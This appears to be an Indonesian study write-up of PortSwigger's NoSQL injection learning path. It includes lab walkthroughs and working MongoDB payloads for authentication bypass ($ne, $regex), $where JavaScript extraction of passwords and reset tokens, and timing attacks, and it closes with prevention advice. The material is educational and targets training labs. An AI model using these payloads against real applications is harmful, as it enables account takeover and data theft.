# NoSQL Injection — PortSwigger Web Security Academy

[🇬🇧 Read in English](nosql-injection-en.md)

﷽

## Apa Ini?

![nosql-injection](images/overview/nosql-injection.png)

Learning path ini membahas deteksi, eksploitasi, dan pencegahan kerentanan NoSQL injection. Kamu akan mempelajari perbedaan antara NoSQL dan SQL injection, cara melakukan NoSQL syntax injection, dan cara menggunakan operator NoSQL untuk memanipulasi kueri.

## Apa Itu NoSQL Injection?

NoSQL injection adalah kerentanan ketika penyerang dapat mengganggu kueri yang dibuat aplikasi ke database NoSQL. NoSQL injection dapat memungkinkan penyerang untuk:

- Melewati mekanisme autentikasi atau proteksi.
- Mengekstrak atau mengubah data.
- Menyebabkan denial of service.
- Mengeksekusi kode di server.

Database NoSQL menyimpan dan mengambil data dalam format selain tabel relasional SQL tradisional. Mereka menggunakan berbagai bahasa kueri, bukan standar universal seperti SQL, dan memiliki lebih sedikit batasan relasional.

## Jenis-Jenis NoSQL Injection

Ada dua jenis NoSQL injection:

- **Syntax injection** - Terjadi ketika kamu dapat merusak sintaks kueri NoSQL, sehingga bisa menyisipkan payload sendiri. Metodologinya mirip dengan SQL injection. Namun sifat serangannya sangat berbeda, karena database NoSQL menggunakan berbagai bahasa kueri, jenis sintaks kueri, dan struktur data yang berbeda.

- **Operator injection** - Terjadi ketika kamu dapat menggunakan operator kueri NoSQL untuk memanipulasi kueri.

Di topik ini, kita akan melihat cara menguji kerentanan NoSQL secara umum, lalu fokus pada masing-masing jenis.

### NoSQL Syntax Injection

Kamu berpotensi mendeteksi kerentanan NoSQL injection dengan mencoba merusak sintaks kueri. Untuk melakukannya, uji setiap input secara sistematis dengan mengirimkan fuzz string dan karakter khusus yang memicu error database atau perilaku lain yang dapat dideteksi jika input tidak disanitasi atau difilter dengan benar oleh aplikasi.

Jika kamu mengetahui bahasa API dari database target, gunakan karakter khusus dan fuzz string yang relevan dengan bahasa tersebut. Jika tidak, gunakan berbagai fuzz string untuk menargetkan beberapa bahasa API.

#### Mendeteksi Syntax Injection di MongoDB

Pertimbangkan aplikasi belanja yang menampilkan produk dalam kategori berbeda. Ketika pengguna memilih kategori *Fizzy drinks*, browser mereka meminta URL berikut:

```url
https://insecure-website.com/product/lookup?category=fizzy
```

Ini menyebabkan aplikasi mengirim kueri JSON untuk mengambil produk relevan dari koleksi `product` di database MongoDB:

```sql
this.category == 'fizzy'
```

Untuk menguji apakah input mungkin rentan, kirimkan fuzz string pada nilai parameter `category`. Contoh string untuk MongoDB adalah:

```sql
' "`{
;$Foo}
$Foo \xYZ
```

Gunakan fuzz string ini untuk membangun serangan berikut:

```url
https://insecure-website.com/product/lookup?category='%22%60%7b%0d%0a%3b%24Foo%7d%0d%0a%24Foo%20%5cxYZ%00
```

Jika ini menyebabkan perubahan dari respons asli, ini dapat mengindikasikan bahwa input pengguna tidak difilter atau disanitasi dengan benar.

>Catatan: Kerentanan NoSQL injection dapat terjadi dalam berbagai konteks, dan kamu perlu menyesuaikan fuzz string. Jika tidak, kamu mungkin hanya memicu error validasi yang membuat aplikasi tidak pernah mengeksekusi kuerimu.

Pada contoh ini, kita menyuntikkan fuzz string melalui URL, sehingga string di-URL-encode. Di beberapa aplikasi, kamu mungkin perlu menyuntikkan payload yang menjadi *'\"`{\r;$Foo}\n$Foo \\xYZ\u0000`*.

#### Menentukan Karakter Mana yang Diproses

Untuk menentukan karakter mana yang diinterpretasikan sebagai sintaks oleh aplikasi, kamu dapat menyuntikkan karakter satu per satu. Misalnya, kamu bisa mengirim `'`, yang menghasilkan kueri MongoDB berikut:

```sql
this.category == '''
```

Jika ini menyebabkan perubahan dari respons asli, ini dapat mengindikasikan bahwa karakter `'` telah merusak sintaks kueri dan menyebabkan syntax error. Kamu dapat mengonfirmasinya dengan mengirimkan string kueri yang valid pada input, misalnya dengan meng-escape tanda kutip:

```sql
this.category == '\''
```

Jika ini tidak menyebabkan syntax error, ini dapat berarti aplikasi rentan terhadap serangan injeksi.

#### Mengonfirmasi Perilaku Kondisional

Setelah mendeteksi kerentanan, langkah berikutnya adalah menentukan apakah kamu dapat memengaruhi kondisi boolean menggunakan sintaks NoSQL.

Untuk mengujinya, kirim dua permintaan: satu dengan kondisi false dan satu dengan kondisi true. Misalnya kamu bisa menggunakan pernyataan kondisional `' && 0 && 'x` dan `' && 1 && 'x` sebagai berikut:

```
https://insecure-website.com/product/lookup?category=fizzy'+%26%26+0+%26%26+'x
```
```
https://insecure-website.com/product/lookup?category=fizzy'+%26%26+1+%26%26+'x
```

Jika aplikasi berperilaku berbeda, ini menunjukkan bahwa kondisi false memengaruhi logika kueri, tetapi kondisi true tidak. Ini mengindikasikan bahwa menyuntikkan sintaks dengan gaya ini memengaruhi kueri di sisi server.

#### Menimpa Kondisi yang Ada

Setelah kamu mengidentifikasi bahwa kamu dapat memengaruhi kondisi boolean, kamu dapat mencoba menimpa kondisi yang ada untuk mengeksploitasi kerentanan. Misalnya, kamu dapat menyuntikkan kondisi JavaScript yang selalu bernilai true, seperti `'||'1'=='1`:

```url
https://insecure-website.com/product/lookup?category=fizzy%27%7c%7c%27%31%27%3d%3d%27%31
```

Ini menghasilkan kueri MongoDB berikut:

```sql
this.category == 'fizzy'||'1'=='1'
```

Karena kondisi yang disuntikkan selalu true, kueri yang dimodifikasi mengembalikan semua item. Ini memungkinkan kamu melihat semua produk di kategori mana pun, termasuk kategori tersembunyi atau tidak diketahui.

> Peringatan: Berhati-hatilah saat menyuntikkan kondisi yang selalu bernilai true ke dalam kueri NoSQL. Meskipun ini mungkin tidak berbahaya dalam konteks awal injeksi, aplikasi sering menggunakan data dari satu permintaan dalam beberapa kueri berbeda. Jika aplikasi menggunakannya saat memperbarui atau menghapus data, misalnya, ini dapat mengakibatkan kehilangan data yang tidak disengaja.

#### Menimpa Kondisi yang Ada - Lanjutan

Kamu juga bisa menambahkan karakter null setelah nilai kategori. MongoDB mungkin mengabaikan semua karakter setelah karakter null. Ini berarti kondisi tambahan pada kueri MongoDB akan diabaikan. Misalnya, kueri mungkin memiliki batasan tambahan `this.released`:

```sql
this.category == 'fizzy' && this.released == 1
```

Batasan `this.released == 1` digunakan untuk hanya menampilkan produk yang sudah dirilis. Untuk produk yang belum dirilis, diasumsikan `this.released == 0`.

Dalam kasus ini, penyerang dapat membangun serangan sebagai berikut:

```url
https://insecure-website.com/product/lookup?category=fizzy'%00
```

Ini menghasilkan kueri NoSQL berikut:

```sql
this.category == 'fizzy'\u000' && this.released == 1
```

Jika MongoDB mengabaikan semua karakter setelah karakter null, persyaratan field released bernilai 1 akan dihapus. Akibatnya, semua produk dalam kategori `fizzy` ditampilkan, termasuk produk yang belum dirilis.

##### Lab: Detecting NoSQL Injection

Filter kategori produk untuk lab ini didukung oleh database MongoDB NoSQL. Filter ini rentan terhadap NoSQL injection.

Untuk menyelesaikan lab, lakukan serangan NoSQL injection yang menyebabkan aplikasi menampilkan produk yang belum dirilis.

<details>
<summary>Detail lab, screenshot & walkthrough 0.1</summary>

**Screenshots:**

![Lab: Detecting NoSQL injection — belum selesai](images/lab-0.1-detecting-nosql-injection/01-open-labs-0.1.png)

![Shop — filter kategori Gifts](images/lab-0.1-detecting-nosql-injection/02-open-gift-parameter-0.1.png)

![Burp — kirim request /filter ke Repeater](images/lab-0.1-detecting-nosql-injection/03-send-to-repeater-0.1.png)

![Repeater — uji tanda kutip tunggal (category=Gifts')](images/lab-0.1-detecting-nosql-injection/04-test-single-quote-0.1.png)

![Repeater — uji komentar '+' (category=Gifts'+')](images/lab-0.1-detecting-nosql-injection/05-test-plus-comment-0.1.png)

![Repeater — URL-encode '+' jadi %2b](images/lab-0.1-detecting-nosql-injection/06-url-encode-plus-0.1.png)

![Repeater — kondisi boolean false (' && 0 && 'x)](images/lab-0.1-detecting-nosql-injection/07-false-boolean-condition-0.1.png)

![Repeater — URL-encode payload boolean](images/lab-0.1-detecting-nosql-injection/08-url-encode-payload-0.1.png)

![Repeater — kondisi boolean true mengembalikan hasil](images/lab-0.1-detecting-nosql-injection/09-true-boolean-condition-0.1.png)

![Repeater — payload selalu true ('||1||')](images/lab-0.1-detecting-nosql-injection/10-always-true-payload-0.1.png)

![Burp — buka respons di browser](images/lab-0.1-detecting-nosql-injection/11-open-response-in-browser-0.1.png)

![Burp — salin URL respons ke browser](images/lab-0.1-detecting-nosql-injection/12-copy-response-url-0.1.png)

![Lab selesai — semua produk tampil](images/lab-0.1-detecting-nosql-injection/13-lab-solved-0.1.png)

##### Tutorial

1. Buka lab dan pilih kategori **Gifts**.
2. Kirim `/filter?category=Gifts` ke **Repeater**.
3. `category=Gifts'` → respons error.
4. `category=Gifts'+'` → masih error; URL-encode jadi `category=Gifts'%2b'` → halaman normal.
5. `category=Gifts' && 0 && 'x` (false) lalu `category=Gifts' && 1 && 'x` (true).
6. Timpa filter dengan `category=Gifts'||1||'`.
7. Semua produk (termasuk belum dirilis) tampil — **lab selesai**.

##### Referensi

<details>
<summary> Portswigger - NoSQL injection - Lab #1 Detecting NoSQL injection — Popo Hack</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=Z1eaH0zi7mk
Tujuan: Video ini menunjukkan cara mengeksploitasi dan menemukan kerentanan NoSQL injection pada lab Web Security Academy (PortSwigger).
</details>

</details>

### NoSQL Operator Injection

Database NoSQL sering menggunakan operator kueri, yang menyediakan cara untuk menentukan kondisi yang harus dipenuhi data agar disertakan dalam hasil kueri. Contoh operator kueri MongoDB meliputi:

- `$where` - Mencocokkan dokumen yang memenuhi ekspresi JavaScript.
- `$ne` - Mencocokkan semua nilai yang tidak sama dengan nilai tertentu.
- `$in` - Mencocokkan semua nilai yang ditentukan dalam sebuah array.
- `$regex` - Memilih dokumen di mana nilai cocok dengan regular expression tertentu.

Kamu mungkin dapat menyuntikkan operator kueri untuk memanipulasi kueri NoSQL. Untuk melakukannya, kirimkan berbagai operator secara sistematis ke berbagai input pengguna, lalu tinjau respons untuk pesan error atau perubahan lainnya.

#### Mengirimkan Query Operator

Dalam pesan JSON, kamu dapat menyisipkan operator kueri sebagai objek bersarang. Misalnya, `{"username":"wiener"}` menjadi `{"username":{"$ne":"invalid"}}`.

Untuk input berbasis URL, kamu dapat menyisipkan operator kueri melalui parameter URL. Misalnya, `username=wiener` menjadi `username[$ne]=invalid`. Jika ini tidak berhasil, kamu bisa mencoba:

1. Ubah metode request dari `GET` menjadi `POST`.
2. Ubah header `Content-Type` menjadi `application/json`.
3. Tambahkan JSON ke body pesan.
4. Suntikkan operator kueri di JSON.

>Catatan: Kamu dapat menggunakan ekstensi Content Type Converter untuk mengonversi metode request secara otomatis dan mengubah request `POST` URL-encoded menjadi JSON.

#### Mendeteksi Operator Injection di MongoDB

Pertimbangkan aplikasi rentan yang menerima username dan password di body request `POST`:

```json
{"username":"wiener", "password":"peter"}
```

Uji setiap input dengan berbagai operator. Misalnya, untuk menguji apakah input username memproses operator kueri, kamu bisa mencoba injeksi berikut:

```json
{"username":{"$ne":"invalid"},"password":"peter"}
```

Jika operator `$ne` diterapkan, ini akan menanyakan semua pengguna dengan username yang tidak sama dengan `invalid`.

Jika input username dan password sama-sama memproses operator, mungkin memungkinkan untuk melewati autentikasi menggunakan payload berikut:

```json
{"username":{"$ne":"invalid"},"password":{"$ne":"invalid"}}
```

Kueri ini mengembalikan semua kredensial login di mana username dan password tidak sama dengan `invalid`. Akibatnya, kamu masuk ke aplikasi sebagai pengguna pertama dalam koleksi.

Untuk menargetkan akun tertentu, kamu dapat membuat payload yang menyertakan username yang diketahui atau yang kamu tebak. Misalnya:

```json
{"username":{"$in":["admin","administrator","superadmin"]},"password":{"$ne":""}}
```

##### Lab: Exploiting NoSQL Operator Injection to Bypass Authentication

Fungsionalitas login untuk lab ini didukung oleh database MongoDB NoSQL. Fitur ini rentan terhadap NoSQL injection menggunakan operator MongoDB.

<details>
<summary>Detail lab, screenshot & walkthrough 0.2</summary>

Untuk menyelesaikan lab, login ke aplikasi sebagai pengguna `administrator`. Kamu dapat login ke akun sendiri menggunakan kredensial berikut: `wiener:peter`.

**Screenshots:**

![Lab: Exploiting NoSQL operator injection to bypass authentication — belum selesai](images/lab-0.2-exploiting-nosql-operator-injection-bypass-authentication/01-open-labs-0.2.png)

![My Account — login sebagai wiener](images/lab-0.2-exploiting-nosql-operator-injection-bypass-authentication/02-login-as-wiener-0.2.png)

![Burp — kirim request login ke Repeater](images/lab-0.2-exploiting-nosql-operator-injection-bypass-authentication/03-send-login-to-repeater-0.2.png)

![Repeater — respons Location menunjukkan wiener](images/lab-0.2-exploiting-nosql-operator-injection-bypass-authentication/04-response-location-wiener-0.2.png)

![Repeater — $regex 'w' + $ne cocok wiener](images/lab-0.2-exploiting-nosql-operator-injection-bypass-authentication/05-regex-w-ne-returns-wiener-0.2.png)

![Repeater — $regex 'a' mengembalikan record tak terduga](images/lab-0.2-exploiting-nosql-operator-injection-bypass-authentication/06-regex-a-unexpected-records-0.2.png)

![Repeater — $regex 'ad' mengembalikan administrator](images/lab-0.2-exploiting-nosql-operator-injection-bypass-authentication/07-regex-ad-returns-admin-0.2.png)

![Repeater — respons redirect sesi admin](images/lab-0.2-exploiting-nosql-operator-injection-bypass-authentication/08-response-redirect-admin-0.2.png)

![Burp — tampilkan respons di browser](images/lab-0.2-exploiting-nosql-operator-injection-bypass-authentication/09-open-response-in-browser-0.2.png)

![Lab selesai — login sebagai administrator](images/lab-0.2-exploiting-nosql-operator-injection-bypass-authentication/10-lab-solved-admin-login-0.2.png)

##### Tutorial

1. Login sebagai `wiener:peter`, kirim `POST /login` ke **Repeater**.
2. Body: `{"username":"wiener","password":"peter"}`.
3. Suntik operator: `{"username":{"$regex":"w"},"password":{"$ne":""}}` → `Location: /my-account?id=wiener`.
4. Target admin: `{"username":{"$regex":"ad"},"password":{"$ne":""}}`.
5. Klik kanan respons → **Show response in browser**.
6. Login sebagai `administrator` — **lab selesai**.

##### Referensi

<details>
<summary> Portswigger - NoSQL injection - Lab #2 Exploiting NoSQL operator injection to bypass authentication — Popo Hack</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=KaCUvVIOXvE
Tujuan: Video ini menunjukkan cara mengeksploitasi NoSQL operator injection untuk bypass autentikasi pada lab Web Security Academy (PortSwigger).
</details>

</details>

### Mengeksploitasi Syntax Injection untuk Mengekstrak Data

Di banyak database NoSQL, beberapa operator atau fungsi kueri dapat menjalankan kode JavaScript terbatas, seperti operator `$where` dan fungsi `mapReduce()` di MongoDB. Ini berarti, jika aplikasi rentan menggunakan operator atau fungsi ini, database dapat mengevaluasi JavaScript sebagai bagian dari kueri. Oleh karena itu, kamu mungkin dapat menggunakan fungsi JavaScript untuk mengekstrak data dari database.

#### Mengekfiltrasi Data di MongoDB

Pertimbangkan aplikasi rentan yang memungkinkan pengguna mencari username terdaftar lain dan menampilkan perannya. Ini memicu request ke URL:

```url
https://insecure-website.com/user/lookup?username=admin
```

Ini menghasilkan kueri NoSQL berikut pada koleksi `users`:

```JavaScript
{"$where":"this.username == 'admin'"}
```

Karena kueri menggunakan operator `$where`, kamu dapat mencoba menyuntikkan fungsi JavaScript ke dalam kueri ini agar mengembalikan data sensitif. Misalnya, kamu bisa mengirim payload berikut:

```JavaScript
admin' && this.password[0] == 'a' || 'a'=='b
```

Ini mengembalikan karakter pertama dari string password pengguna, memungkinkan kamu mengekstrak password karakter demi karakter. Kamu juga dapat menggunakan fungsi JavaScript `match()` untuk mengekstrak informasi. Misalnya, payload berikut memungkinkan kamu mengidentifikasi apakah password mengandung digit:

```JavaScript
admin' && this.password.match(/\d/) || 'a'=='b
```

#### Mengidentifikasi Nama Field

Karena MongoDB menangani data semi-terstruktur yang tidak memerlukan skema tetap, kamu mungkin perlu mengidentifikasi field yang valid dalam koleksi sebelum dapat mengekstrak data menggunakan JavaScript injection.

Misalnya, untuk mengidentifikasi apakah database MongoDB berisi field `password`, kamu bisa mengirimkan payload berikut:

```url
https://insecure-website.com/user/lookup?username=admin'+%26%26+this.password!%3d'
```

Kirim payload lagi untuk field yang ada dan untuk field yang tidak ada. Pada contoh ini, kamu tahu field `username` ada, jadi kamu bisa mengirim payload berikut:

```JavaScript
admin' && this.username!='
admin' && this.foo!='
```

Jika field `password` ada, kamu mengharapkan respons identik dengan respons untuk field yang ada (`username`), tetapi berbeda dengan respons untuk field yang tidak ada (`foo`).

#### Mengidentifikasi Nama Field - Lanjutan

Jika kamu ingin menguji berbagai nama field, kamu dapat melakukan dictionary attack dengan menggunakan wordlist untuk mencoba nama field potensial.

>Catatan: Sebagai alternatif, kamu dapat menggunakan NoSQL operator injection untuk mengekstrak nama field karakter demi karakter. Ini memungkinkan kamu mengidentifikasi nama field tanpa harus menebak atau melakukan dictionary attack. Ini akan dibahas di bagian berikutnya.

##### Lab: Exploiting NoSQL Injection to Extract Data

Fungsionalitas pencarian pengguna (user lookup) untuk lab ini didukung oleh database MongoDB NoSQL. Fitur ini rentan terhadap NoSQL injection.

<details>
<summary>Detail lab, screenshot & walkthrough 0.3</summary>

Untuk menyelesaikan lab, ekstrak password pengguna `administrator`, lalu login ke akunnya. Kamu dapat login ke akun sendiri menggunakan kredensial berikut: `wiener:peter`.

>Catatan: Password hanya menggunakan huruf kecil (lowercase).

**Screenshots:**

![Lab: Exploiting NoSQL injection to extract data — belum selesai](images/lab-0.3-exploiting-nosql-injection-extract-data/01-open-lab-0.3.png)

![My Account — login sebagai wiener](images/lab-0.3-exploiting-nosql-injection-extract-data/02-login-wiener-my-account-0.3.png)

![Burp — request user lookup untuk wiener](images/lab-0.3-exploiting-nosql-injection-extract-data/03-user-lookup-wiener-request-0.3.png)

![Repeater — lookup administrator menampilkan detail user](images/lab-0.3-exploiting-nosql-injection-extract-data/04-lookup-administrator-response-0.3.png)

![Repeater — tanda kutip tunggal menimbulkan error](images/lab-0.3-exploiting-nosql-injection-extract-data/05-single-quote-error-0.3.png)

![Repeater — '+' URL-encoded memulihkan respons valid](images/lab-0.3-exploiting-nosql-injection-extract-data/06-url-encoded-plus-bypass-0.3.png)

![Repeater — kondisi boolean false tanpa user](images/lab-0.3-exploiting-nosql-injection-extract-data/07-false-boolean-condition-0.3.png)

![Repeater — kondisi boolean true mengembalikan administrator](images/lab-0.3-exploiting-nosql-injection-extract-data/08-true-boolean-condition-0.3.png)

![Repeater — uji panjang password > 1](images/lab-0.3-exploiting-nosql-injection-extract-data/09-password-length-greater-than-1-0.3.png)

![Intruder — setup Sniper panjang password](images/lab-0.3-exploiting-nosql-injection-extract-data/10-intruder-password-length-setup-0.3.png)

![Intruder — hasil panjang password](images/lab-0.3-exploiting-nosql-injection-extract-data/11-intruder-password-length-results-0.3.png)

![Intruder — respons panjang password cocok](images/lab-0.3-exploiting-nosql-injection-extract-data/12-password-length-match-response-0.3.png)

![Intruder — respons panjang password tidak cocok](images/lab-0.3-exploiting-nosql-injection-extract-data/13-password-length-no-match-response-0.3.png)

![Repeater — uji karakter password index 0](images/lab-0.3-exploiting-nosql-injection-extract-data/14-test-password-char-index-0-0.3.png)

![Intruder — posisi Cluster bomb](images/lab-0.3-exploiting-nosql-injection-extract-data/15-cluster-bomb-positions-0.3.png)

![Intruder — payload charset Cluster bomb](images/lab-0.3-exploiting-nosql-injection-extract-data/16-cluster-bomb-charset-payload-0.3.png)

![Intruder — pilih tipe serangan Cluster bomb](images/lab-0.3-exploiting-nosql-injection-extract-data/17-select-cluster-bomb-attack-0.3.png)

![Python — skrip ekstraksi (bagian 1)](images/lab-0.3-exploiting-nosql-injection-extract-data/18-python-extraction-script-0.3.png)

![Python — skrip ekstraksi (bagian 2)](images/lab-0.3-exploiting-nosql-injection-extract-data/19-python-extraction-script-part-2-0.3.png)

![Python — output skrip mengekstrak password](images/lab-0.3-exploiting-nosql-injection-extract-data/20-python-script-output-password-0.3.png)

![Intruder — hasil ekstraksi karakter](images/lab-0.3-exploiting-nosql-injection-extract-data/21-intruder-char-extraction-results-0.3.png)

![Login — sebagai administrator](images/lab-0.3-exploiting-nosql-injection-extract-data/22-login-as-administrator-0.3.png)

![Lab selesai — login sebagai administrator](images/lab-0.3-exploiting-nosql-injection-extract-data/23-lab-solved-administrator-0.3.png)

##### Tutorial

1. Login sebagai `wiener:peter`, buka **My account**, kirim user lookup ke **Repeater**.
2. Set `user=administrator` untuk melihat role yang bocor.
3. `user=administrator'` → error; `user=administrator'%2b'` → normal.
4. Panjang: `user=administrator'+%26%26+this.password.length+>+1+||+'a'%3d%3d'b` (true), `>+8` (false) → panjang 8.
5. Karakter: `user=administrator'+%26%26+this.password[0]%3d%3d'w+||+'a'%3d%3d'b` → `w`, lalu `[1]=l`, `[2]=n`, `[3]=p`, `[4]=q`, `[5]=p`, `[6]=h`, `[7]=m`.
6. Password = `wlnpqphm`.
7. Login sebagai `administrator` — **lab selesai**.

##### Referensi

<details>
<summary> Portswigger - NoSQL injection - Lab #3 Exploiting NoSQL injection to extract data — Popo Hack</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=tyRjEuj8sf4
Tujuan: Video ini menunjukkan cara mengeksploitasi NoSQL injection untuk mengekstrak data pada lab Web Security Academy (PortSwigger).
</details>

</details>

### Mengeksploitasi NoSQL Operator Injection untuk Mengekstrak Data

Meskipun kueri asli tidak menggunakan operator yang memungkinkan kamu menjalankan JavaScript arbitrer, kamu mungkin dapat menyuntikkan salah satu operator tersebut sendiri. Kamu kemudian dapat menggunakan kondisi boolean untuk menentukan apakah aplikasi mengeksekusi JavaScript yang kamu suntikkan melalui operator ini.

#### Menyuntikkan Operator di MongoDB

Pertimbangkan aplikasi rentan yang menerima username dan password di body request `POST`:

```json
{
    "username":"wiener",
    "password":"peter"
}
```

Untuk menguji apakah kamu dapat menyuntikkan operator, kamu bisa mencoba menambahkan operator `$where` sebagai parameter tambahan, lalu kirim satu request dengan kondisi bernilai false dan satu lagi bernilai true. Misalnya:

```json
{
    "username":"wiener",
    "password":"peter",
    "$where":"0"
}
```
```json
{
    "username":"wiener",
    "password":"peter",
    "$where":"1"
}
```

#### Mengekstrak Nama Field

Jika kamu telah menyuntikkan operator yang memungkinkan menjalankan JavaScript, kamu mungkin dapat menggunakan metode `keys()` untuk mengekstrak nama field data. Misalnya, kamu bisa mengirim payload berikut:

```json
"$where":"Object.keys(this)[0].match('^.{0}a.*')"
```

Ini memeriksa field data pertama pada objek pengguna dan mengembalikan karakter pertama dari nama field. Ini memungkinkan kamu mengekstrak nama field karakter demi karakter.

#### Mengekfiltrasi Data Menggunakan Operator

Sebagai alternatif, kamu mungkin dapat mengekstrak data menggunakan operator yang tidak memungkinkan menjalankan JavaScript. Misalnya, kamu dapat menggunakan operator `$regex` untuk mengekstrak data karakter demi karakter.

Pertimbangkan aplikasi rentan yang menerima username dan password di body request `POST`. Misalnya:

```json
{
    "username":"myuser",
    "password":"mypass"
}
```

Kamu bisa mulai dengan menguji apakah operator `$regex` diproses sebagai berikut:

```json
{
    "username":"admin",
    "password":{"$regex":"^.*"}
}
```

Jika respons terhadap request ini berbeda dengan respons saat kamu mengirim password salah, ini mengindikasikan aplikasi mungkin rentan. Kamu dapat menggunakan operator `$regex` untuk mengekstrak data karakter demi karakter. Misalnya, payload berikut memeriksa apakah password diawali huruf `a`:

```json
{
    "username":"admin",
    "password":{"$regex":"^a.*"}
}
```

##### Lab: Exploiting NoSQL Operator Injection to Extract Unknown Fields

Fungsionalitas pencarian pengguna untuk lab ini didukung oleh database MongoDB NoSQL. Fitur ini rentan terhadap NoSQL injection.

<details>
<summary>Detail lab, screenshot & walkthrough 0.4</summary>

Untuk menyelesaikan lab, login sebagai `carlos`.

>Tips: Untuk menyelesaikan lab, kamu perlu terlebih dahulu mengekfiltrasi nilai token reset password untuk pengguna `carlos`.

**Screenshots:**

![Lab: Exploiting NoSQL operator injection to extract unknown fields — belum selesai](images/lab-0.4-exploiting-nosql-operator-injection-unknown-fields/01-open-lab-0.4.png)

![Burp — kirim login carlos ke Repeater](images/lab-0.4-exploiting-nosql-operator-injection-unknown-fields/02-send-login-carlos-repeater-0.4.png)

![Repeater — $where false → kredensial tidak valid](images/lab-0.4-exploiting-nosql-operator-injection-unknown-fields/03-where-false-invalid-credentials-0.4.png)

![Repeater — $where true → akun terkunci](images/lab-0.4-exploiting-nosql-operator-injection-unknown-fields/04-where-true-account-locked-0.4.png)

![Lupa password — kirim carlos](images/lab-0.4-exploiting-nosql-operator-injection-unknown-fields/05-forgot-password-carlos-0.4.png)

![Reset password — konfirmasi email](images/lab-0.4-exploiting-nosql-operator-injection-unknown-fields/06-reset-email-confirmation-0.4.png)

![Python — enumerasi key, ekstrak token changePwd](images/lab-0.4-exploiting-nosql-operator-injection-unknown-fields/07-enumerate-keys-extract-changepwd-token-0.4.png)

![Burp — pakai token changePwd di forgot-password](images/lab-0.4-exploiting-nosql-operator-injection-unknown-fields/08-use-changepwd-token-forgot-password-0.4.png)

![Set password baru — carlos](images/lab-0.4-exploiting-nosql-operator-injection-unknown-fields/09-set-new-password-carlos-0.4.png)

![Login — carlos dengan password baru](images/lab-0.4-exploiting-nosql-operator-injection-unknown-fields/10-login-carlos-new-password-0.4.png)

![Lab selesai — login sebagai carlos](images/lab-0.4-exploiting-nosql-operator-injection-unknown-fields/11-lab-solved-carlos-0.4.png)

##### Tutorial

1. Kirim login `carlos` ke **Repeater**; body `{"username":"carlos","password":{"$ne":"test"},"$where":"0"}` → `Invalid username or password`.
2. `$where":"1"` → akun terkunci (injeksi berhasil).
3. Enumerasi key dengan `Object.keys(this)[N].match(...)` → `_id`, `username`, `password`, `email`, `changePwd`.
4. Brute-force token: `this.changePwd.match('^.{N}a.*')` → `changePwd = c878182c04b6387f`.
5. Buka `/forgot-password?changePwd=c878182c04b6387f`, set password baru.
6. Login sebagai `carlos` — **lab selesai**.

##### Referensi

<details>
<summary> Portswigger - NoSQL injection - Lab #4 Exploiting NoSQL operator injection to extract unknown field — Popo Hack</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=tyRjEuj8sf4
Tujuan: Video ini menunjukkan cara mengeksploitasi NoSQL operator injection untuk mengekstrak field yang tidak diketahui pada lab Web Security Academy (PortSwigger).
</details>

</details>

### Injeksi Berbasis Timing

Terkadang memicu error database tidak menyebabkan perbedaan pada respons aplikasi. Dalam situasi ini, kamu masih dapat mendeteksi dan mengeksploitasi kerentanan dengan menggunakan JavaScript injection untuk memicu time delay kondisional.

Untuk melakukan timing-based NoSQL injection:

**Screenshots:**

![Wait response sleep(5000)](images/time-based/01-wait-response-sleep-5000.png)

![Response output with ~5 second delay (5184 ms)](images/time-based/02-response-delay-5184ms.png)

1. Muat halaman beberapa kali untuk menentukan baseline waktu loading.
2. Sisipkan payload berbasis timing ke input. Payload ini menyebabkan penundaan respons yang disengaja saat dieksekusi. Misalnya, `{"$where":"sleep(5000)"}` menyebabkan penundaan 5000 ms jika injeksi berhasil.
3. Identifikasi apakah respons memicu time delay, misalnya jika password diawali huruf `a`:

```json
admin'+function(x){var waitTill = new Date(new Date().getTime() + 5000);while((x.password[0]==="a") && waitTill > new Date()){};}(this)+'
admin'+function(x){if(x.password[0]==="a"){sleep(5000)};}(this)+'
```

### Mencegah NoSQL Injection

Cara yang tepat untuk mencegah serangan NoSQL injection bergantung pada teknologi NoSQL spesifik yang digunakan. Karena itu, disarankan membaca dokumentasi keamanan dari database NoSQL pilihanmu. Meski demikian, panduan umum berikut juga membantu:

- Sanitasi dan validasi input pengguna menggunakan allowlist karakter yang diterima.
- Sisipkan input pengguna menggunakan parameterized queries alih-alih menggabungkan input pengguna langsung ke dalam kueri.
- Untuk mencegah operator injection, terapkan allowlist key yang diterima.

## Selesai! Kamu telah menyelesaikan NoSQL Injection.

**NoSQL Injection (NoSQLi)**

Learning path ini memperkenalkan NoSQL Injection (NoSQLi), kerentanan keamanan web yang memengaruhi aplikasi yang menggunakan database NoSQL. Kamu telah mempelajari cara mendeteksi dan mengeksploitasi NoSQL Injection untuk melewati autentikasi, mengekstrak data tersembunyi, memanipulasi perilaku aplikasi, serta memahami teknik penting untuk mengamankan aplikasi dari serangan NoSQLi.

[PortSwigger – NoSQL Injection Learning Path](https://portswigger.net/web-security/learning-paths/nosql-injection/)

**Status:** Completed ✓
